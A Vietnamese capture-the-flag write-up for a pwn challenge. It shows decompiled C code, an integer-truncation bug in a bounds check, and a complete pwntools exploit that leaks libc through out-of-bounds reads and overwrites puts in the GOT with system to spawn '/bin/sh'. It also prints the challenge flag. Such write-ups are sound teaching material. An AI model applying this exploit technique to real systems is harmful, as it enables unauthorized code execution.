# Tiem bimbim cua HNAIW
## Source code
```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  __int64 v4; // [rsp+0h] [rbp-20h] BYREF
  __int64 v5; // [rsp+8h] [rbp-18h] BYREF
  __int64 v6; // [rsp+10h] [rbp-10h] BYREF
  int v7; // [rsp+1Ch] [rbp-4h] BYREF

  setup(argc, argv, envp);
  puts("[*] Chao mung den voi TIEM BIMBIM CUA HNAIW");
  while ( 1 )
  {
    menu();
    if ( (unsigned int)__isoc99_scanf("%d", &v7) != 1 )
      break;
    switch ( v7 )
    {
      case 1:
        printf("vi tri: ");
        if ( (unsigned int)__isoc99_scanf("%lu", &v6) != 1 )
          return 0;
        printf("gia tri: ");
        if ( (unsigned int)__isoc99_scanf("%lx", &v5) != 1 )
          return 0;
        if ( 8 * (int)v6 <= 31 )
        {
          table[v6] = v5;
          printf("[+] da cap nhat bang gia\n");
        }
        else
        {
          printf("[-] OOB write blocked\n");
        }
        break;
      case 2:
        printf("vi tri: ");
        if ( (unsigned int)__isoc99_scanf("%lu", &v4) != 1 )
          return 0;
        if ( 8 * (int)v4 <= 31 )
          printf("gia tri: %#lx\n", table[v4]);
        else
          printf("[-] OOB read blocked\n");
        break;
      case 3:
        printf("loi nhan: ");
        if ( (unsigned int)__isoc99_scanf("%63s", note) != 1 )
          return 0;
        has_note = 1;
        printf("[+] da luu loi nhan\n");
        break;
      case 4:
        if ( has_note )
          puts(note);
        else
          printf("[-] loi nhan trong\n");
        break;
      case 5:
        printf("Hen gap lai!\n");
        return 0;
      default:
        printf("[-] lua chon khong hop le\n");
        break;
    }
  }
  return 0;
}
int menu()
{
  printf("=== TIEM BIMBIM CUA HNAIW ===\n");
  printf("1. Nhap bang gia bimbim\n");
  printf("2. Xem bang gia bimbim\n");
  printf("3. Ghi loi nhan\n");
  printf("4. In loi nhan\n");
  printf("5. Thoat\n");
  return printf("lua chon> ");
}
```
Code của bài cũng không quá dài khá dễ đọc
## Bug
Bug của bài khá dễ thấy khi v6 được nhập vào dưới dạng %lu nhưng v6 lại được khai báo ở dạng int64 và khi check điều kiện thì v6 cũng được ép kiểu thành int =>Integer overflow

<img width="871" height="244" alt="image" src="https://github.com/user-attachments/assets/33b89942-6ad3-48ca-baa3-1349528e89c5" />


Dẫn tới dù nhập vào một số dương rất lớn nhưng khi ép kiểu có khả năng nó sẽ thành một số âm.Cụ thể `(2 mũ 63)-1` unsigned thì nó là số dương nhưng khi ép kiểu thành int thì nó sẽ thành -1
## How to solve
Cơ chế bảo mật của bài

<img width="1184" height="248" alt="image" src="https://github.com/user-attachments/assets/854072ff-434c-4822-aafe-8fc395253dac" />


Vì có integer overflow nên ta chỉ cần cho index âm vào chỗ got ở phía trước là có thể leak được libc rồi

<img width="509" height="86" alt="image" src="https://github.com/user-attachments/assets/e41575a4-6493-4125-aeec-078d28d5b681" />


 Sau khi leak libc thì nếu ta để ý ta sẽ thấy 2 chi tiết quan trọng sau đầu tiên là partial relro nghĩa là ta có thể overwrite got,thứ 2 là `puts(note);`
 - Nếu nhạy bén ta sẽ thấy ngay nếu thay `puts` thành `system` rồi nhập chuỗi `/bin/sh` vào note là đã có thể thực thi `system('/bin/sh')` rồi
 ## Solution
 ```c
#!/usr/bin/python3
from pwn import *

context.binary = exe = ELF('./chall_patched', checksec=False)
libc = ELF('./libc.so.6', checksec=False) 
context.terminal = ["cmd.exe", "/c", "start", "wt.exe", "wsl.exe", "bash", "-c"]

def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript = '''

        c
        ''')

s  = lambda data               : p.send(data)
sl = lambda data               : p.sendline(data)
sa = lambda msg, data          : p.sendafter(msg, data)
sla= lambda msg, data          : p.sendlineafter(msg, data)
r  = lambda nbytes=4096        : p.recv(nbytes)
ru = lambda msg, drop=True     : p.recvuntil(msg, drop=drop)
rl = lambda                    : p.recvline()
ia = lambda                    : p.interactive()

if args.REMOTE:
    p = remote('127.0.0.1', 1337)
else:
    p = process(exe.path)

input()
###       Leak libc          ###
sla(b'lua chon> ',b'2')
sla(b'vi tri: ',b'9223372036854775804')
ru(b'gia tri: ')
libc_leak=int(r(14),16)
print('libc leak:',hex(libc_leak))
libc.address=libc_leak-0x2044e0
print('libc base:',hex(libc.address))
###       Get shell       ###
system=libc.sym['system']
sla(b'lua chon> ',b'3')
sla(b'loi nhan: ',b'/bin/sh')
sla(b'lua chon> ',b'1')
sla(b'vi tri: ',b'9223372036854775792')
sla(b'gia tri: ',str(hex(system)).encode())
sla(b'lua chon> ',b'4')

ia()
 ```
 ## Flag
 KCSC{Bimbim_Cua_Bimbim_Tom_Bimbim_Muc_Bimbim_Hanh_Snack_Que_Dau_Miu_Miu_Tam_Que_Cay_Bo_Mieng_Bi_Do_Rong_Bien}
 ## Kinh nghiệm và bài học rút ra
 - Bài đòi hỏi chúng ta phải có kiến thức về integer overflow thì mới nhìn ra được lỗi và biết được số nào khi từ unsigned sang int sẽ thành số âm thì mới giải được
 - Ngoài ra ta cần phải bình tĩnh quan sát thật kĩ vì `puts(note)` tuy rất rõ nhưng cũng vừa đủ nhỏ để che mắt chúng ta. 
 - Bài cũng giúp em có cái nhìn khá mới lạ rằng không phải cứ làm theo khuôn mẫu mà phức tạp hóa nó lên đôi khi chỉ cần chậm lại một nhịp quan sát và đơn giản hóa nó đi một tí là được
 
